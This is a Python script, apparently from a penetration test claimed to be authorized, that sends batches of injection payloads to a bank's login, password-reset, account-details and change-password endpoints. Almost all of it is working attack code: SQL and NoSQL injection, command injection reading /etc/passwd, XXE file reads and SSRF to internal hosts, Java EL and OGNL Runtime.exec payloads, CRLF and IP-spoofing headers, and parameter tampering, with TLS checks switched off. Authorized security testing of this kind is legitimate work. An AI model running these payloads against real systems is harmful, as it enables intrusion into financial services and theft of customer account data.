#!/usr/bin/env python3
"""Injection Testing - SQL, NoSQL, Command, LDAP, Template
Authorized Assessment - Vulnerable Co-Operative Urban Bank Ltd"""
import requests, urllib3, time, json
from datetime import datetime
urllib3.disable_warnings()

BASE = "https://bcbf.vulnerable.bank.in"
EVD = "evidence/35_injection_testing.txt"

HDR = {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Real-IP": "0.0.0.0",
    "X-Requested-With": "0.0.0.0",
    "Authorization": "",
    "X-channel": "M",
    "X-Mobile-Version": "1000",
    "X-Mobile-Platform": "android",
}
HDR_JSON = {
    "Content-Type": "application/json",
    "X-Real-IP": "0.0.0.0",
    "Authorization": "",
    "X-channel": "M",
}

lines = []
def log(m): lines.append(m); print(m)

log("=" * 80)
log("EVIDENCE #35 - INJECTION TESTING")
log("SQL / NoSQL / Command / LDAP / Template / Header Injection")
log("=" * 80)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {BASE}")
log(f"Authorization: Written permission from client")
log("")

sess = requests.Session()
sess.verify = False
findings = []
total = 0

def test(method, url, data=None, params=None, headers=None, desc="", json_body=None):
    global total
    total += 1
    h = headers or HDR
    try:
        if method == "POST":
            if json_body:
                r = sess.post(url, json=json_body, headers=h, timeout=15)
            else:
                r = sess.post(url, data=data, headers=h, timeout=15)
        else:
            r = sess.get(url, params=params, headers=h, timeout=15)

        body = r.text[:800].replace("\n", " ")
        status = r.status_code

        # Detection signatures
        sqli_signs = ["sql", "syntax", "mysql", "postgresql", "oracle", "ORA-",
                      "JDBC", "hibernate", "query", "unexpected token",
                      "unterminated", "prepared statement", "parameter index",
                      "column", "table", "database", "schema", "SELECT",
                      "INSERT", "UPDATE", "DELETE", "WHERE", "FROM",
                      "PSQLException", "JDBCException", "DataAccess",
                      "springframework", "jackson", "deserialize",
                      "java.lang", "java.sql", "javax.", "stacktrace",
                      "exception", "NullPointer", "ClassCast", "NumberFormat",
                      "IllegalArgument", "internal server error"]
        nosql_signs = ["mongo", "bson", "objectid", "aggregat"]
        cmd_signs = ["root:", "bin/", "/etc/", "uid=", "gid=", "www-data",
                     "command not found", "permission denied"]
        tmpl_signs = ["49", "7777777", "freemarker", "velocity", "thymeleaf",
                      "template", "render"]

        found_sqli = [s for s in sqli_signs if s.lower() in body.lower()]
        found_nosql = [s for s in nosql_signs if s.lower() in body.lower()]
        found_cmd = [s for s in cmd_signs if s.lower() in body.lower()]
        found_tmpl = [s for s in tmpl_signs if s.lower() in body.lower()]

        severity = "NORMAL"
        if found_cmd:
            severity = "CRITICAL-CMD"
        elif found_sqli and status == 500:
            severity = "HIGH-SQLI"
        elif found_sqli and status == 200:
            severity = "MEDIUM-SQLI"
        elif found_nosql:
            severity = "HIGH-NOSQL"
        elif found_tmpl and status == 200:
            severity = "MEDIUM-TMPL"
        elif status == 500:
            severity = "INTERESTING-500"
        elif status not in [200, 400, 401, 403, 404]:
            severity = "UNUSUAL-STATUS"

        marker = ""
        if severity != "NORMAL":
            marker = f" *** {severity} ***"
            detail = ""
            if found_sqli: detail += f" SQLi signs: {found_sqli}"
            if found_nosql: detail += f" NoSQL signs: {found_nosql}"
            if found_cmd: detail += f" CMD signs: {found_cmd}"
            if found_tmpl: detail += f" TMPL signs: {found_tmpl}"
            findings.append(f"[{severity}] {desc} -> HTTP {status}{detail}")

        log(f"  [{status}]{marker} {desc}")
        log(f"    {body[:400]}")
        return status, body
    except Exception as e:
        log(f"  [ERR] {desc} -> {str(e)[:100]}")
        return 0, str(e)

# ================================================================
# PHASE 1: SQL INJECTION ON LOGIN ENDPOINT
# ================================================================
log("[PHASE 1] SQL Injection - Login Endpoint (/bcbf_app/bc/login)")
log("-" * 60)
log("Backend: Play Framework (Java/Scala) - likely JDBC/Hibernate")
log("")

LOGIN = f"{BASE}/bcbf_app/bc/login"

# SQLi in customerId field
sqli_payloads_id = [
    ("' OR '1'='1", "Classic OR tautology"),
    ("' OR 1=1--", "OR with comment"),
    ("' OR 1=1#", "OR with hash comment"),
    ("1' OR '1'='1' --", "Numeric context OR"),
    ("1 OR 1=1", "Numeric no quotes"),
    ("1; SELECT 1--", "Stacked query"),
    ("1' UNION SELECT NULL--", "UNION probe"),
    ("1' UNION SELECT NULL,NULL,NULL,NULL,NULL--", "UNION 5 cols"),
    ("1' AND SLEEP(2)--", "Time-based blind (MySQL)"),
    ("1' AND pg_sleep(2)--", "Time-based blind (PostgreSQL)"),
    ("1'; WAITFOR DELAY '0:0:2'--", "Time-based blind (MSSQL)"),
    ("1' AND 1=CONVERT(int,(SELECT @@version))--", "Error-based MSSQL"),
    ("1' AND extractvalue(1,concat(0x7e,version()))--", "Error-based MySQL"),
    ("admin'--", "Comment after admin"),
    ("' HAVING 1=1--", "HAVING injection"),
    ("' GROUP BY 1--", "GROUP BY probe"),
    ("1) OR (1=1", "Parenthetical bypass"),
    ("${7*7}", "Expression Language injection"),
    ("#{7*7}", "Spring EL injection"),
    ("1'||'1", "String concatenation Oracle"),
]

for payload, desc in sqli_payloads_id:
    data = {
        "customerId": payload,
        "password": "test",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }
    test("POST", LOGIN, data=data, desc=f"customerId={payload} ({desc})")
    time.sleep(0.3)

# SQLi in password field (with valid BC Agent ID)
log(f"\n  --- SQLi in password field (ID=2, confirmed BC Agent) ---")
sqli_payloads_pw = [
    ("' OR '1'='1", "Classic OR"),
    ("' OR 1=1--", "OR comment"),
    ("anything' OR '1'='1", "Anything OR"),
    ("' OR 1=1 LIMIT 1--", "OR with LIMIT"),
    ("admin'--", "admin comment"),
    ("') OR ('1'='1", "Paren OR"),
    ("' UNION SELECT 1,2,3,4,5--", "UNION in password"),
]

for payload, desc in sqli_payloads_pw:
    data = {
        "customerId": "2",
        "password": payload,
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }
    test("POST", LOGIN, data=data, desc=f"password={payload} ({desc})")
    time.sleep(0.3)

# ================================================================
# PHASE 2: SQL INJECTION ON FORGOT PASSWORD
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 2] SQL Injection - Forgot Password Endpoint")
log("-" * 60)

FORGOT = f"{BASE}/bcbf_app/customer/forgot_password_otp"

sqli_forgot = [
    {"customerId": "' OR '1'='1", "mobile": "9999999999", "channel": "M"},
    {"customerId": "1' OR 1=1--", "mobile": "9999999999", "channel": "M"},
    {"customerId": "1", "mobile": "' OR '1'='1", "channel": "M"},
    {"customerId": "1' UNION SELECT NULL,NULL,NULL--", "mobile": "9999999999", "channel": "M"},
    {"customerId": "1; SELECT 1--", "mobile": "9999999999", "channel": "M"},
    {"customerId": "${7*7}", "mobile": "9999999999", "channel": "M"},
    {"customerId": "1", "mobile": "9999999999", "channel": "M", "panNumber": "' OR '1'='1"},
]

for d in sqli_forgot:
    desc_parts = [f"{k}={v}" for k, v in d.items() if "'" in str(v) or "$" in str(v) or "#" in str(v)]
    desc = f"forgot_pw: {', '.join(desc_parts) if desc_parts else 'all fields'}"
    test("POST", FORGOT, data=d, desc=desc)
    time.sleep(0.3)

# ================================================================
# PHASE 3: SQL INJECTION ON ACCOUNT-DETAILS (accepts params unauth)
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 3] SQL Injection - Account Details Endpoint")
log("-" * 60)

ACCT = f"{BASE}/bcbf_app/bc/account-details"

sqli_acct = [
    {"accountNo": "' OR '1'='1", "customerId": "1"},
    {"accountNo": "1' UNION SELECT NULL--", "customerId": "1"},
    {"accountNo": "1", "customerId": "' OR '1'='1"},
    {"accountNo": "1' AND 1=1--", "customerId": "1"},
    {"accountNo": "1' AND 1=2--", "customerId": "1"},
    {"accountNo": "1; SELECT 1--", "customerId": "1"},
    {"accountNo": "1'||'1", "customerId": "1"},
    {"accountNo": "-1 OR 1=1", "customerId": "1"},
]

for p in sqli_acct:
    desc_parts = [f"{k}={v}" for k, v in p.items() if "'" in str(v) or "OR" in str(v)]
    test("GET", ACCT, params=p, desc=f"account-details: {', '.join(desc_parts)}")
    time.sleep(0.3)

# ================================================================
# PHASE 4: NoSQL INJECTION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 4] NoSQL Injection Testing")
log("-" * 60)

# JSON-based NoSQL injection on login
nosql_payloads = [
    {"customerId": {"$gt": ""}, "password": {"$gt": ""}, "isEncrypted": "0", "channel": "M"},
    {"customerId": {"$ne": ""}, "password": {"$ne": ""}, "isEncrypted": "0", "channel": "M"},
    {"customerId": {"$regex": ".*"}, "password": {"$regex": ".*"}, "isEncrypted": "0", "channel": "M"},
    {"customerId": "2", "password": {"$gt": ""}, "isEncrypted": "0", "channel": "M"},
    {"customerId": {"$where": "1==1"}, "password": "test", "isEncrypted": "0", "channel": "M"},
]

for payload in nosql_payloads:
    desc = f"NoSQL: {json.dumps(payload)[:100]}"
    test("POST", LOGIN, json_body=payload, headers=HDR_JSON, desc=desc)
    time.sleep(0.3)

# URL-encoded NoSQL
nosql_url = [
    {"customerId[$gt]": "", "password[$gt]": "", "isEncrypted": "0", "channel": "M"},
    {"customerId[$ne]": "invalid", "password[$ne]": "invalid", "isEncrypted": "0", "channel": "M"},
    {"customerId[$regex]": ".*", "password[$regex]": ".*", "isEncrypted": "0", "channel": "M"},
]

for payload in nosql_url:
    desc = f"NoSQL URL-enc: {str(payload)[:100]}"
    test("POST", LOGIN, data=payload, desc=desc)
    time.sleep(0.3)

# ================================================================
# PHASE 5: COMMAND INJECTION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 5] Command Injection Testing")
log("-" * 60)

cmd_payloads = [
    ("1;id", "semicolon id"),
    ("1|id", "pipe id"),
    ("1`id`", "backtick id"),
    ("1$(id)", "subshell id"),
    ("1;cat /etc/passwd", "semicolon passwd"),
    ("1|cat /etc/passwd", "pipe passwd"),
    ("1\nid", "newline id"),
    ("1%0aid", "null byte + id"),
]

# Test in customerId
for payload, desc in cmd_payloads:
    data = {
        "customerId": payload,
        "password": "test",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }
    test("POST", LOGIN, data=data, desc=f"CMD customerId: {desc}")
    time.sleep(0.3)

# Test in deviceXMLData (potential XML/command processing)
for payload, desc in [("1;id", "semicolon"), ("$(id)", "subshell"), ("{{7*7}}", "SSTI")]:
    data = {
        "customerId": "2",
        "password": "test",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": payload,
    }
    test("POST", LOGIN, data=data, desc=f"CMD deviceXMLData: {desc}")
    time.sleep(0.3)

# ================================================================
# PHASE 6: HEADER INJECTION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 6] Header Injection Testing")
log("-" * 60)

# Inject via X-dev header (customerId is reflected)
header_tests = [
    ({"X-dev": "1\r\nX-Injected: true"}, "CRLF in X-dev"),
    ({"X-dev": "<script>alert(1)</script>"}, "XSS in X-dev"),
    ({"Authorization": "' OR '1'='1"}, "SQLi in Authorization"),
    ({"X-Real-IP": "127.0.0.1"}, "Localhost IP spoof"),
    ({"X-Real-IP": "10.10.0.1"}, "Internal IP spoof"),
    ({"X-Forwarded-For": "127.0.0.1"}, "XFF localhost"),
    ({"X-Forwarded-For": "10.10.0.1"}, "XFF internal IP"),
    ({"X-channel": "' OR '1'='1"}, "SQLi in X-channel"),
]

for extra_hdrs, desc in header_tests:
    h = dict(HDR)
    h.update(extra_hdrs)
    data = {
        "customerId": "2",
        "password": "test",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }
    test("POST", LOGIN, data=data, headers=h, desc=f"Header: {desc}")
    time.sleep(0.3)

# ================================================================
# PHASE 7: XML/XXE INJECTION (via deviceXMLData)
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 7] XML/XXE Injection via deviceXMLData")
log("-" * 60)

xxe_payloads = [
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><PidData>&xxe;</PidData>',
     "XXE file read /etc/passwd"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><PidData>&xxe;</PidData>',
     "XXE file read /etc/hostname"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:8383/dds/">]><PidData>&xxe;</PidData>',
     "XXE SSRF to internal DDS service"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://10.10.0.1:10812/">]><PidData>&xxe;</PidData>',
     "XXE SSRF to internal backend"),
    ('<PidData><Data type="X">AAAA</Data><Skey ci="20221021">BBBB</Skey></PidData>',
     "Minimal PID XML structure"),
]

for payload, desc in xxe_payloads:
    data = {
        "customerId": "2",
        "password": "test",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": payload,
    }
    test("POST", LOGIN, data=data, desc=f"XXE: {desc}")
    time.sleep(0.3)

# ================================================================
# PHASE 8: TEMPLATE / EXPRESSION LANGUAGE INJECTION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 8] Template / Expression Language Injection")
log("-" * 60)
log("Play Framework uses Scala templates / potential EL injection")

el_payloads = [
    ("${7*7}", "EL basic math"),
    ("#{7*7}", "Spring EL math"),
    ("{{7*7}}", "Jinja2/Angular SSTI"),
    ("${T(java.lang.Runtime).getRuntime().exec('id')}", "Java Runtime exec"),
    ("${applicationScope}", "App scope dump"),
    ("${class.forName('java.lang.Runtime')}", "Class forName"),
    ("%{7*7}", "OGNL injection"),
    ("${#rt=@java.lang.Runtime@getRuntime(),#rt.exec('id')}", "OGNL exec"),
]

for payload, desc in el_payloads:
    # Test in customerId
    data = {
        "customerId": payload,
        "password": "test",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }
    test("POST", LOGIN, data=data, desc=f"EL customerId: {desc}")
    time.sleep(0.3)

# Test EL in forgot password
for payload, desc in [("${7*7}", "EL"), ("{{7*7}}", "SSTI"), ("%{7*7}", "OGNL")]:
    data = {"customerId": payload, "mobile": "9999999999", "channel": "M"}
    test("POST", FORGOT, data=data, desc=f"EL forgot_pw: {desc}")
    time.sleep(0.3)

# ================================================================
# PHASE 9: PARAMETER TAMPERING / TYPE JUGGLING
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 9] Parameter Tampering & Type Juggling")
log("-" * 60)

tamper_tests = [
    # isEncrypted manipulation
    ({"customerId": "2", "password": "test", "isEncrypted": "1", "channel": "M",
      "customerIdEncy": "NA", "deviceXMLData": ""}, "isEncrypted=1"),
    ({"customerId": "2", "password": "test", "isEncrypted": "-1", "channel": "M",
      "customerIdEncy": "NA", "deviceXMLData": ""}, "isEncrypted=-1"),
    ({"customerId": "2", "password": "test", "isEncrypted": "true", "channel": "M",
      "customerIdEncy": "NA", "deviceXMLData": ""}, "isEncrypted=true"),
    # channel manipulation
    ({"customerId": "2", "password": "test", "isEncrypted": "0", "channel": "W",
      "customerIdEncy": "NA", "deviceXMLData": ""}, "channel=W (web)"),
    ({"customerId": "2", "password": "test", "isEncrypted": "0", "channel": "A",
      "customerIdEncy": "NA", "deviceXMLData": ""}, "channel=A (admin?)"),
    # Extra parameters
    ({"customerId": "2", "password": "test", "isEncrypted": "0", "channel": "M",
      "customerIdEncy": "NA", "deviceXMLData": "", "role": "admin"}, "role=admin param"),
    ({"customerId": "2", "password": "test", "isEncrypted": "0", "channel": "M",
      "customerIdEncy": "NA", "deviceXMLData": "", "isAdmin": "true"}, "isAdmin=true"),
    ({"customerId": "2", "password": "test", "isEncrypted": "0", "channel": "M",
      "customerIdEncy": "NA", "deviceXMLData": "", "bypass": "1"}, "bypass=1"),
    # customerIdEncy manipulation
    ({"customerId": "2", "password": "test", "isEncrypted": "0", "channel": "M",
      "customerIdEncy": "2", "deviceXMLData": ""}, "customerIdEncy=2 (same as id)"),
    ({"customerId": "2", "password": "test", "isEncrypted": "1", "channel": "M",
      "customerIdEncy": "2", "deviceXMLData": ""}, "encrypted=1 + ency=2"),
]

for data, desc in tamper_tests:
    test("POST", LOGIN, data=data, desc=f"Tamper: {desc}")
    time.sleep(0.3)

# ================================================================
# PHASE 10: CHANGE PASSWORD ENDPOINT INJECTION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 10] Injection on change_password Endpoint (active, returns 200)")
log("-" * 60)

CHANGEPW = f"{BASE}/bcbf_app/customer/change_password"

changepw_tests = [
    {"customerId": "' OR '1'='1", "newPassword": "Test@2026", "channel": "M"},
    {"customerId": "2", "newPassword": "' OR '1'='1", "channel": "M"},
    {"customerId": "1", "oldPassword": "' OR '1'='1", "newPassword": "Test@2026", "channel": "M"},
    {"customerId": "${7*7}", "newPassword": "Test@2026", "channel": "M"},
    {"customerId": "2", "newPassword": "Test@2026", "channel": "M", "token": "' OR '1'='1"},
]

for data in changepw_tests:
    sqli_fields = [f"{k}={v}" for k, v in data.items() if "'" in str(v) or "$" in str(v)]
    test("POST", CHANGEPW, data=data, desc=f"change_pw: {', '.join(sqli_fields)}")
    time.sleep(0.3)

# ================================================================
# SUMMARY
# ================================================================
log(f"\n{'=' * 80}")
log("SUMMARY")
log("=" * 80)
log(f"Total injection attempts: {total}")
log(f"Findings: {len(findings)}")

if findings:
    # Sort by severity
    critical = [f for f in findings if "CRITICAL" in f]
    high = [f for f in findings if "HIGH" in f]
    medium = [f for f in findings if "MEDIUM" in f]
    interesting = [f for f in findings if "INTERESTING" in f or "UNUSUAL" in f]

    if critical:
        log(f"\nCRITICAL ({len(critical)}):")
        for f in critical: log(f"  {f}")
    if high:
        log(f"\nHIGH ({len(high)}):")
        for f in high: log(f"  {f}")
    if medium:
        log(f"\nMEDIUM ({len(medium)}):")
        for f in medium: log(f"  {f}")
    if interesting:
        log(f"\nINTERESTING ({len(interesting)}):")
        for f in interesting: log(f"  {f}")
else:
    log("\nNo injection vulnerabilities detected.")
    log("The backend appears to use parameterized queries or input sanitization.")
log("=" * 80)

with open(EVD, "w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
